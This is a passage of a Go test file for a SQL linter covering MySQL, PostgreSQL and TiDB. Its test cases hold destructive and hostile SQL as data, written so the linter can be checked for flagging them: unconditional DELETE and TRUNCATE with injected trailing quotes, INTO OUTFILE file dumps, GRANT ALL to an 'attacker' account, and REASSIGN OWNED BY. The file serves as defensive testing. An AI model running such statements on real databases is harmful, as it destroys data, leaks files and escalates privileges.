			{"pg_tautology_prefix_trailing_unclosed_quote", EnginePostgreSQL, "DELETE FROM users WHERE 1=1; SELECT '", RuleDMLTautologyWhere},
			{"pg_writable_cte_prefix_trailing_unclosed_quote", EnginePostgreSQL, "WITH d AS (DELETE FROM users RETURNING *) SELECT 1; SELECT '", RuleDMLMissingWhere},
			{"pg_explain_analyze_delete_prefix_trailing_quote", EnginePostgreSQL, "EXPLAIN ANALYZE DELETE FROM users; SELECT '", RuleDMLMissingWhere},
			{"pg_copy_delete_prefix_trailing_quote", EnginePostgreSQL, "COPY (DELETE FROM users RETURNING *) TO STDOUT; SELECT '", RuleDMLMissingWhere},
			{"mysql_cte_delete_prefix_trailing_quote", EngineMySQL, "WITH c AS (SELECT 1) DELETE FROM users; SELECT '", RuleDMLMissingWhere},
			{"pg_rule_truncate_prefix_trailing_quote", EnginePostgreSQL, "CREATE RULE r AS ON SELECT TO v DO INSTEAD TRUNCATE users; SELECT '", RuleDestructiveDropOrTruncate},
			// Single malformed statement fallback coverage (TRUNCATE / embedded writable CTE / EXPLAIN ANALYZE).
			{"pg_single_malformed_with_delete", EnginePostgreSQL, "WITH d AS (DELETE FROM users RETURNING *) SELECT '", RuleDMLMissingWhere},
			{"pg_single_malformed_rule_truncate", EnginePostgreSQL, "CREATE RULE r AS ON SELECT TO v DO INSTEAD TRUNCATE users '", RuleDestructiveDropOrTruncate},
		}
		for _, tc := range cases {
			t.Run(tc.name, func(t *testing.T) {
				res, err := Lint(tc.engine, tc.sql)
				if err != nil {
					t.Fatalf("Lint(%s) err = %v", tc.engine, err)
				}
				if !res.HasCriticalFindings {
					t.Fatalf("expected hasCriticalFindings=true for %q, got risk=%s findings=%+v", tc.sql, res.RiskLevel, res.Findings)
				}
				if !hasRule(res, tc.rule) {
					t.Fatalf("expected %s for %q, got %+v", tc.rule, tc.sql, res.Findings)
				}
				if !hasRule(res, RuleSQLParseError) {
					t.Fatalf("expected SQL_PARSE_ERROR for trailing lex error %q, got %+v", tc.sql, res.Findings)
				}
			})
		}
	})

	// [pi P1] MySQL NATURAL JOIN has nil Condition; must not panic and must extract both tables.
	t.Run("mysql_natural_join_no_panic_extracts_both_tables", func(t *testing.T) {
		res, err := Lint(EngineMySQL, "SELECT * FROM orders NATURAL JOIN customers LIMIT 10")
		if err != nil {
			t.Fatalf("Lint NATURAL JOIN: %v", err)
		}
		got := map[string]bool{}
		for _, r := range res.ReferencedTables {
			got[r.Table] = true
		}
		if !got["orders"] || !got["customers"] || len(res.ReferencedTables) != 2 {
			t.Fatalf("expected [orders, customers], got %+v", res.ReferencedTables)
		}
	})

	// [pi P1] ORDER BY subqueries in MySQL and PG + PG nested CTE scope isolation.
	t.Run("order_by_subquery_and_pg_nested_cte_scope", func(t *testing.T) {
		for _, eng := range []string{EngineMySQL, EnginePostgreSQL} {
			res, err := Lint(eng, "SELECT o.id FROM orders o ORDER BY (SELECT max(t.priority) FROM tasks t WHERE t.order_id = o.id) LIMIT 10")
			if err != nil {
				t.Fatalf("Lint(%s) ORDER BY subquery: %v", eng, err)
			}
			got := map[string]bool{}
			for _, r := range res.ReferencedTables {
				got[r.Table] = true
			}
			if !got["orders"] || !got["tasks"] || len(res.ReferencedTables) != 2 {
				t.Fatalf("%s ORDER BY subquery expected [orders, tasks], got %+v", eng, res.ReferencedTables)
			}
		}

		resNested, err := Lint(EnginePostgreSQL, `
			SELECT 1 WHERE EXISTS (
				WITH recent AS (SELECT id FROM orders)
				SELECT 1 WHERE EXISTS (SELECT id FROM recent)
			)
		`)
		if err != nil {
			t.Fatalf("Lint PG nested CTE: %v", err)
		}
		if len(resNested.ReferencedTables) != 1 || resNested.ReferencedTables[0].Table != "orders" {
			t.Fatalf("PG nested CTE leaked CTE name: want strictly [orders], got %+v", resNested.ReferencedTables)
		}
	})

	// [pi P1] MySQL joined UPDATE / DELETE marks only mutated targets as Mutating=true.
	t.Run("mysql_joined_update_and_delete_mutating_attribution", func(t *testing.T) {
		resUpd, err := Lint(EngineMySQL, "UPDATE orders o JOIN customers c ON c.id = o.customer_id SET o.status = 'queued' WHERE o.id = 1")
		if err != nil {
			t.Fatalf("Lint joined UPDATE: %v", err)
		}
		byName := map[string]TableRef{}
		for _, r := range resUpd.ReferencedTables {
			byName[r.Table] = r
		}
		if !byName["orders"].Mutating || byName["customers"].Mutating {
			t.Fatalf("joined UPDATE attribution = %+v, want orders.Mutating=true customers.Mutating=false", byName)
		}

		resDel, err := Lint(EngineMySQL, "DELETE o FROM orders o JOIN customers c ON c.id = o.customer_id WHERE o.id = 1")
		if err != nil {
			t.Fatalf("Lint joined DELETE: %v", err)
		}
		byNameDel := map[string]TableRef{}
		for _, r := range resDel.ReferencedTables {
			byNameDel[r.Table] = r
		}
		if !byNameDel["orders"].Mutating || byNameDel["customers"].Mutating {
			t.Fatalf("joined DELETE attribution = %+v, want orders.Mutating=true customers.Mutating=false", byNameDel)
		}

		// Schema-qualified SET target against unqualified base table must still mark base table Mutating=true.
		resQual, err := Lint(EngineMySQL, "UPDATE orders JOIN customers c ON c.id = orders.customer_id SET shop.orders.status = 'queued' WHERE orders.id = 1")
		if err != nil {
			t.Fatalf("Lint schema-qualified joined UPDATE: %v", err)
		}
		byNameQual := map[string]TableRef{}
		for _, r := range resQual.ReferencedTables {
			byNameQual[r.Table] = r
		}
		if !byNameQual["orders"].Mutating || byNameQual["customers"].Mutating {
			t.Fatalf("schema-qualified joined UPDATE attribution = %+v, want orders.Mutating=true customers.Mutating=false", byNameQual)
		}

		// Unqualified column in joined UPDATE stays conservatively mutating on all joined tables.
		resUnqual, err := Lint(EngineMySQL, "UPDATE orders o JOIN customers c ON c.id = o.customer_id SET status = 'queued' WHERE o.id = 1")
		if err != nil {
			t.Fatalf("Lint unqualified joined UPDATE: %v", err)
		}
		for _, r := range resUnqual.ReferencedTables {
			if !r.Mutating {
				t.Fatalf("unqualified joined UPDATE must conservatively mark %s Mutating=true", r.Table)
			}
		}
	})

	// [pi P1] PG integer division truncation (1 / 2 == 0) must not emit false critical tautology.
	t.Run("pg_integer_division_not_false_tautology", func(t *testing.T) {
		res, err := Lint(EnginePostgreSQL, "UPDATE t SET x = 1 WHERE (1 / 2) NOT IN (0, 2)")
		if err != nil {
			t.Fatalf("Lint PG integer division: %v", err)
		}
		if res.HasCriticalFindings || hasRule(res, RuleDMLTautologyWhere) {
			t.Fatalf("PG (1 / 2) NOT IN (0, 2) must not trigger false tautology, got %+v", res.Findings)
		}
	})

	// [Polish] PG REASSIGN OWNED BY flagged as PRIVILEGE_ESCALATION (AST and fallback).
	t.Run("pg_reassign_owned_privilege_escalation", func(t *testing.T) {
		for _, sql := range []string{
			"REASSIGN OWNED BY app_user TO postgres",
			"REASSIGN OWNED BY app_user TO '",
		} {
			res, err := Lint(EnginePostgreSQL, sql)
			if err != nil {
				t.Fatalf("Lint PG REASSIGN OWNED: %v", err)
			}
			if !res.HasCriticalFindings || !hasRule(res, RulePrivilegeEscalation) {
				t.Fatalf("expected PRIVILEGE_ESCALATION for %q, got %+v", sql, res.Findings)
			}
		}
	})
}

func TestLint_TiDBSkipsMySQLDDLLockRiskButPreservesSafetyRules(t *testing.T) {
	if got, err := NormalizeEngine("TiDB"); err != nil || got != EngineTiDB {
		t.Fatalf("NormalizeEngine(TiDB) = (%q, %v), want (%q, nil)", got, err, EngineTiDB)
	}

	// MySQL flags DDL_LOCK_RISK when ALGORITHM/LOCK clauses are omitted; TiDB runs
	// online schema changes natively and must skip the MySQL-only DDL_LOCK_RISK rule.
	alterSQL := "ALTER TABLE orders ADD COLUMN discount_cents BIGINT NOT NULL DEFAULT 0, ADD INDEX idx_status (status)"
	mysqlRes, err := Lint(EngineMySQL, alterSQL)
	if err != nil {
		t.Fatalf("Lint MySQL ALTER: %v", err)
	}
	if !hasRule(mysqlRes, RuleDDLLockRisk) {
		t.Fatalf("expected MySQL ALTER to flag %s, got %+v", RuleDDLLockRisk, mysqlRes.Findings)
	}
	tidbRes, err := Lint(EngineTiDB, alterSQL)
	if err != nil {
		t.Fatalf("Lint TiDB ALTER: %v", err)
	}
	if tidbRes.Engine != EngineTiDB {
		t.Fatalf("tidbRes.Engine = %q, want %q", tidbRes.Engine, EngineTiDB)
	}
	if hasRule(tidbRes, RuleDDLLockRisk) {
		t.Fatalf("TiDB ALTER must skip MySQL-only %s, got %+v", RuleDDLLockRisk, tidbRes.Findings)
	}

	// Safety and destructive rules MUST remain enforced on TiDB.
	for _, tc := range []struct {
		name     string
		sql      string
		wantRule string
	}{
		{"drop_table", "DROP TABLE orders", RuleDestructiveDropOrTruncate},
		{"truncate_table", "TRUNCATE TABLE orders", RuleDestructiveDropOrTruncate},
		{"delete_missing_where", "DELETE FROM orders", RuleDMLMissingWhere},
		{"update_tautology", "UPDATE orders SET status = 'cancelled' WHERE 1 = 1", RuleDMLTautologyWhere},
		{"rce_outfile", "SELECT * FROM orders INTO OUTFILE '/tmp/dump.csv'", RuleRCEFileExfil},
		{"privilege_escalation", "GRANT ALL PRIVILEGES ON *.* TO 'attacker'@'%'", RulePrivilegeEscalation},
	} {
		t.Run(tc.name, func(t *testing.T) {
			res, err := Lint(EngineTiDB, tc.sql)
			if err != nil {
				t.Fatalf("Lint TiDB %s: %v", tc.name, err)
			}
			if !res.HasCriticalFindings || !hasRule(res, tc.wantRule) {
				t.Fatalf("TiDB %s expected critical %s, got risk=%s findings=%+v", tc.name, tc.wantRule, res.RiskLevel, res.Findings)
			}
		})
	}
}
